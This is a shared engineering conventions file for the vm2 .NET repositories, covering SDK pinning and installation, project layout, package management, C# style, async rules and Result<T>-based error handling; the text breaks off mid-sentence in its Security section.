# vm2 Shared Conventions

<!-- length-review: keep together -- one shared conventions file, synced verbatim to every repo -->

<!-- TOC tocDepth:2..4 chapterDepth:2..6 -->

- [vm2 Shared Conventions](#vm2-shared-conventions)
  - [Workspace and Repository](#workspace-and-repository)
    - [Local Workspace](#local-workspace)
    - [.NET SDKs](#net-sdks)
    - [Project Structure](#project-structure)
    - [Shared Content and Synchronization](#shared-content-and-synchronization)
  - [Build](#build)
    - [Build Configuration, TFMs, RIDs, and Preprocessor Symbols](#build-configuration-tfms-rids-and-preprocessor-symbols)
    - [Dependency Management](#dependency-management)
    - [AOT and Trimming](#aot-and-trimming)
  - [Writing C#](#writing-c)
    - [General C# Coding Conventions](#general-c-coding-conventions)
      - [Naming](#naming)
    - [Async](#async)
    - [Error Handling](#error-handling)
      - [`Result<T>` and railway-oriented programming (ROP)](#resultt-and-railway-oriented-programming-rop)
      - [The `Do` / `TryDo` pattern](#the-do--trydo-pattern)
    - [API surface vs. inner workings](#api-surface-vs-inner-workings)
    - [Logging and Observability](#logging-and-observability)
    - [Performance](#performance)
    - [Security](#security)
    - [Services](#services)
  - [Verifying](#verifying)
    - [Testing](#testing)
    - [Performance Benchmarks](#performance-benchmarks)
  - [Shipping](#shipping)
    - [Git and PR Hygiene](#git-and-pr-hygiene)
    - [CI / GitHub Actions](#ci--github-actions)
      - [Quoting GitHub Actions Expressions in Shell Steps](#quoting-github-actions-expressions-in-shell-steps)
      - [Escaping Free-Form Text in Workflow Commands](#escaping-free-form-text-in-workflow-commands)
      - [GitHub Actions Expressions: `&&`/`||` Is Not If/Then/Else](#github-actions-expressions--is-not-ifthenelse)
    - [Bash](#bash)
  - [Documentation](#documentation)
    - [Markdown](#markdown)
  - [For AI Coding Assistants](#for-ai-coding-assistants)
    - [Code Generation and File Editing](#code-generation-and-file-editing)
    - [Code Reviews](#code-reviews)
    - [Language and Writing Quality](#language-and-writing-quality)

<!-- /TOC -->

The *vm2* family of repositories (packages, solutions, etc.) **share a common set of conventions** for the directory structure,
project structure, coding style, documentation style, Git and PR hygiene, and more. This file documents these shared conventions
to ensure **consistency across all repositories** and to provide guidance for contributors.

The key words **MUST**, **MUST NOT**, **SHOULD**, **SHOULD NOT**, and **MAY** in this document are to be interpreted as
described in [RFC 2119](https://www.rfc-editor.org/rfc/rfc2119).

> [!IMPORTANT]
> **These are defaults with reasons, not dogma.** Always question a rule rather than obey it reflexively: a rule earns the
> burden of proof for *following* it, and an exception earns the burden of proof for *breaking* it — adjudicate each case on its
> merits, not on the rule's authority. You **MAY** break any convention here when you can articulate why its underlying reason
> does not apply to the case at hand — but you **MUST** record that rationale in writing (a code comment, the `CLAUDE.md`, or
> the PR description), so the exception is a documented, auditable decision rather than silent drift. An undocumented deviation
> is a violation; a documented, well-argued one is the process working.

First exceptions. The repositories vm2.DevOps and vm2.Templates have their own rules for some files:

- the repository `vm2.DevOps` is the vm2 specific and opinionated set of Bash scripts and tools. It assumes that:
  - all vm2 repositories are cloned under a common directory specified by the environment variable `VM2_REPOS`
  - all .NET projects follow the same structure outlined in the templates - the source of truth
  - there is one source of truth in the `vm2.Templates` repo that dictates the common structure and shared content of some files
    in each repository
- the repository `vm2.Templates` where the templates for vm2 projects live. The templates are the source of truth for structure
  and shared content, including this file.

> [!NOTE]
> This file is **copied *identically* to each repo's `.github/` directory** via `diff-shared.sh`. The canonical source of truth
> is `vm2.Templates/templates/AddNewPackage/content/.github/CONVENTIONS.md`. **Edit the canonical copy first**, then propagate
> with `diff-shared.sh`. Repo-specific overrides belong in `CLAUDE.md` and possibly in `copilot-instructions.md`, not here.

## Workspace and Repository

### Local Workspace

The vm2.DevOps tools assume one shared workstation layout:

- **Linux, or WSL on Windows.** The tooling is bash-only. On Windows, work inside WSL with the clones in the WSL file
  system, not under `/mnt/c`, where git and `dotnet` are much slower.
- **`$VM2_REPOS`: one directory that contains all vm2 clones side by side** (default `$HOME/repos/vm2`). Export it in
  your shell profile, e.g. `export VM2_REPOS="$HOME/repos/vm2"` in `~/.bashrc`. The scripts resolve it from
  `--vm2-repos`, then `$VM2_REPOS`, then the parent of the vm2.DevOps clone, then the default; the vm2.Templates
  post-actions use `$VM2_REPOS` directly, so it **MUST** be exported.
- **vm2.DevOps and vm2.Templates MUST be cloned into `$VM2_REPOS`.** Most tools also require both to be on `main`,
  clean, and up to date with `origin/main`; `--current-branch` relaxes that for testing only.
- **Repository identity: the GitHub repository name is the source of truth.** A local clone's directory **MUST** have exactly
  the same name as its GitHub repository, including case. Clone with `git clone https://github.com/vmelamed/<repo>.git` (HTTPS)
  or `git clone git@github.com:vmelamed/<repo>.git` (SSH) **without the &lt;directory&gt; argument**. The vm2.DevOps tools that
  work across repositories read their repo list from `$vm2_repositories` (`scripts/bash/lib/_constants.sh`) and use each entry
  both as the directory name under `$VM2_REPOS` and as the GitHub repository name, so a clone under a different name is skipped
  by some of them and mis-addressed by others. Compare the names case-sensitively: GitHub resolves repository names
  case-insensitively, but Linux file systems do not.

### .NET SDKs

Each repository pins its exact .NET SDK in `global.json` (`"version"`, with `"rollForward": "disable"`). The pin is exact on
purpose: the SDK determines the versions of implicit package references (e.g. `Microsoft.NET.ILLink.Tasks`), so a different
SDK on a workstation than in CI changes `packages.lock.json`, and CI's locked-mode restore fails with `NU1004`. With
`"disable"`, the mismatch fails early and locally instead.

How `dotnet` picks the SDK:

- **From the current directory, not from the project argument.** `dotnet` searches for `global.json` upward from the current
  directory and applies its `rollForward` policy. `dotnet restore ../vm2.Ulid/vm2.Ulid.slnx`, run from inside vm2.DevOps,
  uses vm2.DevOps's `global.json`, not vm2.Ulid's. Scripts that work across repositories **MUST** run `dotnet` with the
  repository as the current directory (`(cd "$repo" && dotnet …)`).
- **No match, no command.** When no installed SDK satisfies the pin, every SDK command (`build`, `restore`, `test`, `pack`,
  `tool`, even `--version`) fails with exit code 155 and "A compatible .NET SDK was not found". So `dotnet --version`, run
  in a repository, is the check that the repository can build: it prints the SDK that `global.json` selects, or fails and
  names the requested version and the `global.json` file.

> [!WARNING]
> Although the .NET SDK allows comments and trailing commas in `global.json`, the scripts in vm2.DevOps expect strict JSON.

Repositories **MAY** pin different SDKs: a new SDK is adopted repository by repository (e.g. a gradual move to the next
.NET version), not in one sweep. A workstation therefore needs **several SDKs side by side**, and that rules out apt:

- **Do not install the .NET SDK with apt** (neither from Ubuntu's nor from Microsoft's `packages.microsoft.com` feed). apt
  has one package per channel (`dotnet-sdk-10.0`), so it holds exactly one 10.0 SDK, and every upgrade *replaces* it.
  After the upgrade, every repository still pinned to the previous SDK stops building.
- **Install with Microsoft's [`dotnet-install.sh`](https://learn.microsoft.com/dotnet/core/tools/dotnet-install-script)
  into one user-owned root**, `~/.dotnet` (the script's default). Install each SDK that a repository pins; they coexist,
  and `dotnet` picks the right one per repository:

    ```bash
    curl -sSL https://dot.net/v1/dotnet-install.sh -o ~/dotnet-install.sh && chmod +x ~/dotnet-install.sh
    ~/dotnet-install.sh --version 10.0.404              # the exact "version" from a repository's global.json
    dotnet --list-sdks                                  # what is installed
    ```

- **Point the environment at it** in `~/.profile` (not only `~/.bashrc`: VS Code's WSL server and other non-interactive
  shells may not read it). `DOTNET_ROOT` is how applications and global tools find the runtime; `PATH` is how the shell
  finds `dotnet`:

    ```bash
    export DOTNET_ROOT="$HOME/.dotnet"
    export PATH="$DOTNET_ROOT:$DOTNET_ROOT/tools:$PATH"
    ```

- **Remove any apt-installed .NET** (`sudo apt remove --purge 'dotnet-*' 'aspnetcore-*'`), so that `/usr/bin/dotnet` does
  not compete with `~/.dotnet/dotnet` on the `PATH`. `which dotnet` **MUST** print `~/.dotnet/dotnet`.
- **Tools that run with a minimal `PATH`** (e.g. the vm2.DevOps bats tests, `env -i PATH=/usr/local/bin:/usr/bin:/bin …`)
  need a link: `sudo ln -s ~/.dotnet/dotnet /usr/local/bin/dotnet`. `dotnet` resolves the link, so it still finds the SDKs
  in `~/.dotnet`.
- **Updates are manual.** Without apt, runtime security patches do not arrive by themselves: install the new SDK with
  `dotnet-install.sh`, then bump `global.json` and regenerate the lock files (`dotnet restore --force-evaluate`) in the
  repositories that adopt it.

> [!WARNING]
> Although the .NET SDK allows comments and trailing commas in `global.json`, the scripts in vm2.DevOps expect strict JSON.

CI needs none of this: the workflows install the SDK with `actions/setup-dotnet` and `global-json-file: global.json`, so
each runner gets exactly the SDK that the repository pins.

### Project Structure

- Solutions: **`.slnx` format** (Visual Studio 2022+ and Visual Studio Code)
- `global.json` for SDK version control
- `Directory.Build.props` for shared build settings, including:
  - TFM (target framework moniker, e.g. net11.0)
  - compile, test and packaging options
  - artifacts layout
  - common packages, usings, frameworks and tools
  - MinVer used properties
  - export various properties in the form of messages that can be read by the DevOps system
  - allows for specifying custom properties and packages specific for the repository
- `Directory.Packages.props` for centralized package version management
- Project files: **SDK-style**. Prefer minimal `*.csproj` with shared settings in `Directory.Build.props`
- Global usings: defined in **`usings.cs`** per project
- Standard folder layout:
  - `.github/` — GitHub-specific files and configs
    - AI-specific guidance and conventions (`CONVENTIONS.md` and/or `copilot-instructions.md`)
    - pull request templates (`PULL_REQUEST_TEMPLATE.md`)
  - `.github/workflows/` — GitHub Actions CI/CD (`CI.yaml`, `Prerelease.yaml`, `Release.yaml`, `ClearCache.yaml`,
    `RebuildBenchHistory.yaml`)
  - `src/` — source code for deliverables
  - `tests/` — test projects (xUnit v3, FluentAssertions, NSubstitute, MTP v2)
  - `benchmarks/` — BenchmarkDotNet projects (desirable)
  - `examples/` — usage examples (desirable; prefer single-file programs)
  - `docs/` — documentation beyond README.md (optional)
  - `scripts/` — helper scripts (optional)
- **Package-first artifact identity**:
  - Package ID: `vm2.<Package>` or `vm2.<Package>.<Feature>`
  - Assembly name: `vm2.<Package>` or `vm2.<Package>.<Feature>`
- Repository names: see [Local Workspace](#local-workspace) — the GitHub repository name is the source of truth
- **Always set `<RootNamespace>` explicitly** in every `*.csproj`
- **Always set `<OutputType>` explicitly** in every `*.csproj`
- Test projects — assembly: `<Package>.Tests`; namespace: `vm2.Tests.<Package>[.<Feature>]`. Note the placement of the `Tests`
  segment and the mirroring of the assembly structure: it helps avoid symbol conflicts. Always `<OutputType>Exe</OutputType>`
  for xUnit v3 + MTP v2.
- Benchmark projects — assembly: `<Package>.Benchmarks`; namespace: `vm2.Benchmarks.<Package>[.<Feature>]`. Note the placement
  of the `Benchmarks` segment and the mirroring of the assembly structure: it helps avoid symbol conflicts. Always use
  `<OutputType>Exe</OutputType>` for benchmark projects using BenchmarkDotNet. BenchmarkDotNet requires benchmarks to live in a
  console application.
- Do not mix naming strategies within a single repository

### Shared Content and Synchronization

- **Edit shared files at their canonical source, never in a consumer repo.** Files synced by `diff-shared.sh` (mapped in
  `diff-shared.config.json`) are sourced from `vm2.Templates` (the `AddNewPackage` content). Edit the canonical copy
  first, then propagate with `diff-shared.sh`. See vm2.Templates/templates/AddNewPackage/content/diff-shared.config.json for
  default configuration details. The configuration can be overridden in the other repos in a `diff-shared.custom.json` file.
  For the three toolchain files (`global.json`, `Directory.Build.props`, and `Directory.Packages.props`), any action applies
  only when the repository's .NET channel and SDK versions match the source of truth.

## Build

### Build Configuration, TFMs, RIDs, and Preprocessor Symbols

- **`Directory.Build.props` is the single source of truth for `TargetFramework` and the artifacts output layout**
  (`ArtifactsPath`, `UseArtifactsOutput`). Workflows and scripts **MUST NOT** duplicate or override these — they read build
  output locations, they do not decide them. This extends to every CLI flag and environment variable that threads one of these
  build-controlled values through a script (`--configuration`/`CONFIGURATION`, `--framework`/`FRAMEWORK`, `--runtime`/`RUNTIME`,
  `--artifacts-path`/`ARTIFACTS_PATH`, and any `dotnet-version`/`target-framework` workflow input): these exist as escape valves
  for a rare, deliberate exception, not as a general-purpose override mechanism. If a script or workflow ends up setting one of
  these to something other than its resolved default, that **MUST** be justified in writing — a comment at the override site, or
  the PR description — not merely "because the parameter is there." `Configuration`'s own narrow exception (below) is the model
  to follow: a named, human-triggered escape hatch with a stated reason, not a value CI computes or forwards by default.
  Conversely, an input or CLI flag that no caller ever sets to anything but the default is not a reserved knob — it is dead
  weight that has silently drifted from what the workflow actually does; remove it rather than leave it standing.
- **The Runtime Identifier (RID) is deliberately left unset (`""`) today.** Every package builds portable, framework-dependent,
  OS/architecture-agnostic output — no `RuntimeIdentifier` is set anywhere. This is why `runner-os` (and the `runners-os` matrix
  in `_ci.yaml`) currently only selects which OS *runs* the build/test/benchmark step; it has no effect on the artifact itself,
  since the output is the same regardless of runner. **If AOT publishing is introduced, RID becomes mandatory and MUST be
  derived from the runner**, not hardcoded once for all of them (e.g. `ubuntu-latest` → `linux-x64`,
  `windows-latest` → `win-x64`, `macos-latest` → `osx-arm64`). Treat `runner-os` as the future RID axis already in place,
  waiting for AOT to need it.
- **`Configuration` defaults to `Release` and is defined in `Directory.Build.props`.** Workflow logic **MUST NOT** branch on or
  override `Configuration`. There is currently no scenario that justifies CI choosing anything else.
- **`dotnet build <solution>` silently resolves Configuration to "Debug" in CI** which is not desirable. This default is
  overridden by **`Directory.Solution.props`: in CI environment it sets `Configuration` to `Release`.**
- **Warnings are errors.** `Directory.Build.props` sets `TreatWarningsAsErrors=true` and `AnalysisLevel=latest`. Fix a warning
  rather than suppress it; a suppression **MUST** state its justification (`[SuppressMessage(..., Justification = "...")]`, or a
  comment next to the `#pragma` or the `.editorconfig` entry).
- **Keep the number of CI-driven preprocessor symbols to a minimum.** Today there is one symbol: `SHORT_RUN`, which is
  auto-defined by `Directory.Build.props` for local benchmark builds and added explicitly in CI only for a `push` to a non-main
  branch with no open PR yet (a faster, less comprehensive benchmark run; the PR-triggered run does the full one). It is also
  suggested to the user via a default input when the CI is triggered manually — with `workflow_dispatch`. Every other CI path
  (`pull_request`, `push` to `main`) leaves `preprocessor-symbols` empty. Adding a new symbol is a deliberate ecosystem-wide
  decision, not a per-repo convenience — propose it here first.

### Dependency Management

- **We fully embrace [Central Package Management (CPM)](https://learn.microsoft.com/nuget/consume-packages/central-package-management).**
  Every package version is defined in one place, `Directory.Packages.props`; the `*.csproj` files and `Directory.Build.props`
  reference packages **without versions**
- **Restore with `dotnet restore --use-lock-file`** to pin exact versions; commit `packages.lock.json` for predictable builds
- **Build with `dotnet restore --use-lock-file ... && dotnet build --no-restore ...`**
- **Refresh the lock files after every change to a toolchain file**: run `dotnet restore --force-evaluate` in the repository
  and commit the regenerated `packages.lock.json` files together with the change. Otherwise CI's locked-mode restore may fail
  with `NU1004`. This applies to people and scripts alike, and all three files affect the resolved packages:
  - `Directory.Packages.props`: the package versions, both in the shared block and in the repository's own section
  - `Directory.Build.props`: the packages common to all projects (e.g. `MinVer`) and the target framework
  - `global.json`: the SDK version, which determines the versions of the implicit packages (e.g. `Microsoft.NET.ILLink.Tasks`)
- **Package versions have one writer: `update-packages.sh`** (vm2.DevOps). It updates the shared block in the source of truth,
  which `diff-shared.sh` then copies to the repositories, and each repository's own section in place. Dependabot does not
  update NuGet packages: it would edit the shared block in each repository on its own. Its security-update PRs are off for
  the same reason; its *alerts* stay on. Dependabot updates only GitHub Actions: in vm2.DevOps's workflows, and in the
  template's workflows in vm2.Templates, which `diff-shared.sh` then copies.
- **Known vulnerabilities fail the restore**: `Directory.Build.props` sets `NuGetAuditLevel` to `moderate`, and with warnings as
  errors the NuGet audit warnings (`NU1902`-`NU1904`) are errors, locally and in CI.

### AOT and Trimming

Scope via `Directory.Build.props` (folder-based conditions):

- **Test and benchmark projects** — AOT and trim checks are not enabled (using the SDK defaults)
- **Product projects** — AOT and trim checks are enabled, unless code or dependencies explicitly require otherwise:
  `IsAotCompatible=true`, `VerifyReferenceAotCompatibility=true`, `EnableTrimAnalyzer=true`, `IsTrimmable=true`

Diagnostic classification:

- `IL2026` family — trimming compatibility; fix with `DynamicallyAccessedMembersAttribute` or
  `RequiresUnreferencedCodeAttribute` at the API boundary
- `IL3050` family — AOT dynamic-code; fix by removing dynamic patterns or annotating with
  `RequiresDynamicCodeAttribute`; split into AOT-safe core + non-AOT companion if the surface is large
- `IL3058` — referenced assembly not marked AOT-compatible

IL warning suppression policy:

- **Do not suppress IL warnings** (`IL2xxx`, `IL3xxx`) by default
- Only suppress when the safety argument is explicit, tested, and documented
- If suppression seems like the easiest fix, stop and re-evaluate the API design first

If strict AOT/trimming is not worth it for a specific product project, opt out explicitly in `*.csproj` with documented
rationale in README/CHANGELOG/PR.

## Writing C\#

### General C# Coding Conventions

- **See the repo's `.editorconfig` first** — it is authoritative for style and analyzers
- Use file-scoped namespaces
- Use implicit usings for common namespaces (defined in `usings.cs`) or `<Using Include="..." />` in `*.csproj` and
  `Directory.Build.props`
- Use `record` for immutable data models and DTOs
- Use `readonly record struct` for small immutable value objects (e.g. `Ulid`, `Result<T>`)
- Use `internal` accessibility by default; **`public` only for intentional API surface**. To expose internal members to test
  projects, use the `InternalsVisibleTo` attribute rather than making them `public`
- Use `sealed` by default. Open **only** when extensibility is required and justified
- Use **instance methods for a type's own algebra; extension methods only to adapt what you don't own.** A method's natural home
  is ***inside*** the type when the type is yours and the method is part of its core behavior — it gets direct access to private
  state (no widening the public surface just to feed a helper), it is discoverable on `.` without an import, and the type's
  behavior stays cohesive in one file. Reach for an **extension method** when, and only when:

  - the receiver is a type you **do not own** (`Task<T>`, `IEnumerable<T>`, `Func<>`, `Nullable<T>`, a third-party type) — you
    *cannot* add an instance method, so lifting/adapting it (`.MapAsync`, `.Traverse`, `.ToResult`) **MUST** be an extension.
    This is why LINQ and most FP combinators over BCL types are extensions;
  - the operation is defined over a **pattern across several types** rather than one type (`Traverse`, `Sequence`, `Apply`), so
    no single type is its home.

  Do **not** scatter a type's own core operations (e.g. `Option<T>.Map`/`Bind`, `Result<T>.Ensure`/`Tap`) into external static
  classes; keep them inside the type. When extensions are unavoidable, group them in one clearly named static class per concern
  (`OptionExtensions`, `ResultAsyncExtensions`) so the out-of-type code is organized, not sprinkled.
- **Compose, do not impersonate.** A type **MUST NOT** implement an interface (or expose a conversion) merely to borrow the
  ergonomics that come with *being that thing* when it is not semantically *that thing*. Gain a capability from the *language
  pattern* the feature binds to (compile-time duck typing, e.g. the query-expression pattern), not from a false `is-a`. For
  example, support LINQ query syntax over a monad by giving it `Select`/`SelectMany`/`Where` **methods** rather than
  implementing `IEnumerable<T>` — a monad (`Option<T>`, `Result<T>`, `Task<T>`) is **not** a collection, and claiming to be one
  floods its surface with meaningless operators (`OrderBy`, `Zip`, `Chunk`), re-opens throwing extractors (`First`, `Single`)
  that bypass the type's own safety, and boxes the value. This is distinct from *prefer composition over inheritance*: that rule
  governs implementation **reuse** (`has-a` over `extends-a`); this one governs interface **honesty** (do not advertise an
  identity you do not have).
- Use expression-bodied members when trivial and readable (one-liners, simple getters)
- Prefer `var` when the type is obvious from the right-hand side
- **Always enable nullable reference types**; treat warnings as design feedback
- **Avoid static mutable state** unless guarded with `System.Threading.Lock`; for read-mostly state, publish immutable snapshots
  via `Interlocked.Exchange`. Use `ReaderWriterLockSlim` only when measurements justify it.
- Prefer `[GeneratedRegex(...)]` partial methods over `new Regex(..., RegexOptions.Compiled)` for static patterns
- Prefer **dependency injection** over service locator
- Use `System.TimeProvider` (.NET 8+) for time abstraction; `FakeTimeProvider` in tests — **never** a homegrown `IClock`
- Use guard clauses at method entry (throw early; no nested pyramids)
- All public interfaces **MUST** validate their input parameters and throw appropriate exceptions (e.g., `ArgumentNullException`,
  `ArgumentException`) for invalid arguments **even** if nullable references are enabled
- Prefer pattern matching (`is`, `switch` expressions) over `if`/`else` chains when semantically clearer
- Do not use curly braces for single-line blocks unless they improve readability
- `#region` / `#endregion` are acceptable for logical grouping in larger files and for interface implementations

#### Naming

Follow the naming conventions from .editorconfig, e.g., PascalCase for types and methods, camelCase for locals and parameters.
There are also a few rules for the following elements that cannot be defined in .editorconfig:

- Prefer **domain-first public API type names** without suffixes unless required to avoid symbol conflicts
- Commands: imperative — `PlaceOrderCommand`
- Handlers: command name + `...Handler` suffix — `PlaceOrderCommandHandler`
- Events: past tense + `Event` suffix — `OrderPlacedEvent`

### Async

- Suffix async methods with `Async`
- Thread a `CancellationToken ct` through all async call chains
- **No fire-and-forget** except documented background operations with proper error handling and logging
- Use `ValueTask` only when allocation reduction is measurable (hot paths, cached results)
- Library code **SHOULD** use `ConfigureAwait(false)` on every `await`. Without it, a consumer with a `SynchronizationContext`
  (WPF, WinForms, legacy ASP.NET) that blocks on the returned task can deadlock. Application and test code need not.
  (Analyzer `CA2007` can enforce it; with warnings as errors, scope it to product projects only.)
- Use **async-only for I/O-bound surfaces.** Where an operation is genuinely I/O-bound, expose **only** the async form — no
  synchronous twin. The only way to offer a sync twin over an async internal is sync-over-async (`.Result` /
  `.GetAwaiter().GetResult()`), which risks thread-pool starvation and deadlocks; refusing the sync twin is refusing to
  ship that hazard. (Precedent: the EF Core Cosmos DB provider is async-only and throws on synchronous calls.)
- Scope the rule to genuinely I/O-bound work. Code **MUST NOT** fake async over CPU-bound or in-memory work (no `Task.Run`
  wrappers to present an async face); pure-computation packages stay synchronous.
- An inherited or otherwise unavoidable synchronous seam (e.g. a sync interface member the type **MUST** implement) **MUST**
  throw a clear usage exception (e.g. "this API is async-only; call `…Async`"), never silently block via sync-over-async.
- Prefer the asynchronous BCL interfaces — `IAsyncDisposable` over `IDisposable`, `IAsyncEnumerable<T>` over
  `IEnumerable<T>` — so async-only surfaces have no synchronous dead ends.
- A library **MUST NOT** ship sync-over-async on a consumer's behalf. A consumer trapped in an inherently synchronous context
  owns that bridge; the library does not relocate the hazard into itself.

### Error Handling

**The governing rule — exceptions guard the contract; results carry outcomes:**

> An **exception** means *the caller or the environment is broken*: a precondition was violated (a caller bug) or the machine
> failed (a catastrophe). A **`Result<T>`** means *the operation executed correctly and legitimately did not succeed* — a normal
> alternate outcome the caller is expected to branch on.

The deciding axis is **contractual outcome vs. contract violation**, **NOT** *recoverable vs. unrecoverable*. A failure
**MAY** be unrecoverable and still be a `Result` (for signature visibility, allocation cost, and error accumulation); a
failure **MAY** be trivially recoverable and still be an exception, because it was a caller bug.

- Expected, correct-usage failures (not-found, business-invariant violation, etc.) **SHOULD** be modeled as `Result<T>`.
- Caller mistakes — invalid arguments, violated preconditions the caller could have checked upfront, API misuse — **MUST**
  throw (the `ArgumentException` family). Fail fast and loud; these are bugs, not outcomes. This is **argument
  validation** and is distinct from **invariant validation** (below), which returns a `Result`.
- Unrecoverable or catastrophic failures (I/O loss, OOM) **MUST** propagate to a single top-level boundary handler. Code **MUST
  NOT** wrap every call in `try`/`catch`, and **MUST NOT** catch base-class `Exception` to repackage it as a `Result` — that
  hides bugs and catastrophes that **MUST** surface loudly. Convert an exception to a `Result` only at a specific boundary,
  catching a **specific, known** exception type that represents an expected outcome (e.g. via a `Try(...)` combinator).
- **MUST NOT use exceptions for expected control flow.** **MUST NOT swallow exceptions** — at minimum log or rethrow.

#### `Result<T>` and railway-oriented programming (ROP)

- `Result<T>` and its `Error` hierarchy live in **`vm2.Functional`**. `Result<T>` is a `readonly record struct`; `Error` is a
  polymorphic class hierarchy matched (via `switch`) at the boundary — the ROP analogue of a `catch` series.
- Compose fallible steps with combinators (`Bind`, `Map`, `Ensure`, `Tap`, `Match`). The upstream-failure short-circuit
  **MUST** live in the combinators, written once; business functions take the **unwrapped** value and return `Result<T>`, and
  **MUST NOT** re-check upstream failure. Inside a pipeline, `Match` is the only place where it leaves the rails. Adapter
  layers at the API boundary (the `bool TryDo` and `Do` forms below) **MAY** read `IsSuccess`/`Value` directly.
- Invariant validation **MUST** accumulate **all** failures into one `AggregateError` (applicative), not just the first.
- The property `Error.Code`, when present, is a **stable, external contract** for consumers that cannot see the CLR type (API
  clients, localization, telemetry). It **SHOULD** be namespaced as `<resource>.<kind>` (e.g. `order.not_found`,
  `file.not_found`) and match its granularity to how consumers branch. Derive its value from a stable **domain term**, not from
  the CLR type name. Each code's value **SHOULD** be defined as a `public const string` (e.g.,
  `public const string ErrorCode = "order.not_found";`) and passed to the base constructor, so consumers can match on it in
  `switch` patterns without repeating the literal; a type with several codes exposes one constant per code. The code **MAY** be
  omitted entirely for purely internal errors (discriminate by type instead). For coarse in-process handling shared across
  several codes, you **MAY** also use a marker interface (e.g. `INotFoundError`) alongside the specific `Code`.

#### The `Do` / `TryDo` pattern

When an operation's failure may be *either* a caller bug *or* an expected outcome depending on the call site, prefer exposing
**all three** forms (generalizing the BCL's `Parse`/`TryParse` pair, with a third, functional form as the core: a `TryDo`
overload that returns `Result<T>`):

1. `Result<T> TryDo(...)` — core implementation. Use at **boundaries** (untrusted input, optional presence) where a failure is
   an expected outcome to branch on. This **SHOULD** be the default layer for FP-aware code.  For example:

    ```csharp
    Result<T> TryDo(...) { /* core logic */ return outcome; }

    ...
    // caller:
    return TryDo(...).Match(
                          onSuccess: value => Render(value),        // e.g. returns a JSON string
                          onFailure: error => RenderError(error)    // also returns a JSON string representing the error
                        );
    ```

1. `bool TryDo(..., out T value)` — this is the classic .NET pattern for expected failures without exceptions. For example,
   `int.TryParse`. This method **SHOULD** invoke the `TryDo` from the FP layer and **SHOULD NOT** implement the logic
   itself. It returns `true` on success, `false` on failure, and **MUST NOT** throw for expected failures; it **MAY** throw for
   caller bugs. Offer this form only when the operation has one failure mode, or callers never need to
   tell the modes apart. For example:

    ```csharp
    bool TryDo(..., [MaybeNullWhen(false)] out T value)
    {
        var result = TryDo(...);

        value = result.IsSuccess ? result.Value : default;

        // note: there is no information about the error itself
        return result.IsSuccess;
    }

    ...
    // caller:
    if (!TryDo(..., out var value))
      HandleFailure();
    ```

1. `T Do(...)` — the bare-named method throws an exception on failure. Use at **trusted internal call sites** where a failure is
   a bug or by consumers who prefer exceptions over `Result<T>`. The thrown exception **SHOULD** carry the full failure detail
   (e.g. every validation failure, like a good parser). For example:

    ```csharp
    T Do(...) => TryDo(...).Match(
                                onSuccess: v => v,
                                onFailure: e => e.Code switch {
                                                    AbcError.ErrorCode => throw new AbcException(e.Message),
                                                    XyzError.ErrorCode => throw new XyzException(e.Message),
                                                    _ => throw new CatchAllException(e.Message) } );

    ...
    // caller:
    try
    {
        var value = Do(...);
        ...
    }
    catch (AbcException) { /* handle */ }
    catch (XyzException) { /* handle */ }
    catch (CatchAllException) { /* handle */ }
    ```

Concrete instances: `Validate` / `TryValidate`, `Find` / `TryFind`, `Get` / `TryGet`. The layered forms make the functional
dependency **opt-in**:

- a consumer who does not want railway-oriented code uses the throwing `Do` form, catches ordinary exceptions, and never uses
  `vm2.Functional`'s types
- a consumer who prefers the classic .NET pattern uses `bool TryDo(..., out var value)` and likewise never uses
  `vm2.Functional`'s types
- `Result<T> TryDo(...)` is for consumers who opt into `Result` and FP patterns

> [!IMPORTANT]
>
> - `async` methods cannot have `out` parameters, so the `bool` form has no async counterpart: use
>   `Task<Result<T>> TryDoAsync(..., CancellationToken ct)` instead.
> - A `ref struct` (e.g. `Span<T>`) cannot be the `T` of `Result<T>`, cannot be captured by the combinators' lambdas, and
>   cannot be a parameter of an async method. Span-based sync operations keep their logic in a non-lambda core; async
>   operations take `Memory<T>`/`ReadOnlyMemory<T>` instead.

### API surface vs. inner workings

- Opinionated third-party libraries (e.g. FluentValidation) are **implementation details**. They **MUST NOT** appear on the
  public surface; wrap them behind a clean vm2 interface (`IValidatable`) so consumers see `Result` / `Validate`, never the
  library's vocabulary.
- The public surface **MUST** expose only vm2-owned outcome types (`Result<T>`, `Error`). Code **MUST NOT** surface a
  third-party `Result` / `Either` / `OneOf` type — its version bumps would become your breaking changes.
- A type on a **published** API surface is a binary-compatibility commitment. A `vm2.Functional` type **MUST** be stabilized
  (shape locked, edge cases such as the `default(Result<T>)` state decided, tests in place) **before** it appears on a
  published stable signature.
  <!-- TODO: enforce the commitment. `EnablePackageValidation` is on, but without `PackageValidationBaselineVersion` it only
  checks consistency between the TFMs of the current package, never against the last published version. Options: set the
  baseline, and/or `Microsoft.CodeAnalysis.PublicApiAnalyzers` (PublicAPI.Shipped.txt / PublicAPI.Unshipped.txt).
  Preferred: `pack.sh` derives the baseline at pack time, never committed: the last stable version that the feed actually
  serves (`dotnet package search <id> --exact-match`; or `git describe` from `HEAD^` as a fallback), passed as
  `-p:PackageValidationBaselineVersion=...`, and omitted when nothing is published yet. Run it in `_pack.yaml` too, so a
  breaking PR fails in CI; an intentional break commits a `CompatibilitySuppressions.xml`. Details: vm2.DevOps
  scratch-todo.md, item O. Decide in a separate PR, then replace this TODO with one rule. -->
- Async surfaces are `ValueTask<Result<T>>` / `Task<Result<T>>`; the async combinator family (`BindAsync`, `MapAsync`,
  `EnsureAsync`) **MUST** be provided so the double-wrapped result composes without hand-unwrapping.

### Logging and Observability

- **MUST use `ILogger<T>`** with structured logging (message templates with named placeholders, never interpolated strings); use
  `[LoggerMessage]` source-generated methods on hot paths.
- **MUST NOT log sensitive data** (PII, secrets, etc.). **Use logger scopes** for context; never string concatenation in
  messages.

### Performance

- `AsNoTracking()` for read-only EF queries
- Prefer lazy evaluation with iterators (`yield return`) over eager materialization for sequences
- Prefer lazy initialization (`Lazy<T>`, `Lazy<T>(LazyThreadSafetyMode.*)`) for expensive objects
- No unnecessary `ToList()` inside query pipelines
- `ReadOnlySpan<char>` for parsing hot paths
- `stackalloc` for small buffers with heap fallback for large inputs

### Security

- No embedded secrets — secure storage, user secrets, or environment variables only
- Validate all external inputs at system boundaries
- Principle of least privilege throughout
- Prefer quantum-resistant algorithms for cryptography where applicable
- **Use a URN for the unique identifier of a resource that we own and define** — an XML schema or namespace, a serialization
  format, an encryption key, an organizational resource, etc. (e.g., `urn:schemas-vm-com:Linq-Expressions-Serialization-Json`).
  A URN names the resource without implying it can be retrieved over the network, which a URL does. Storage keys are a separate
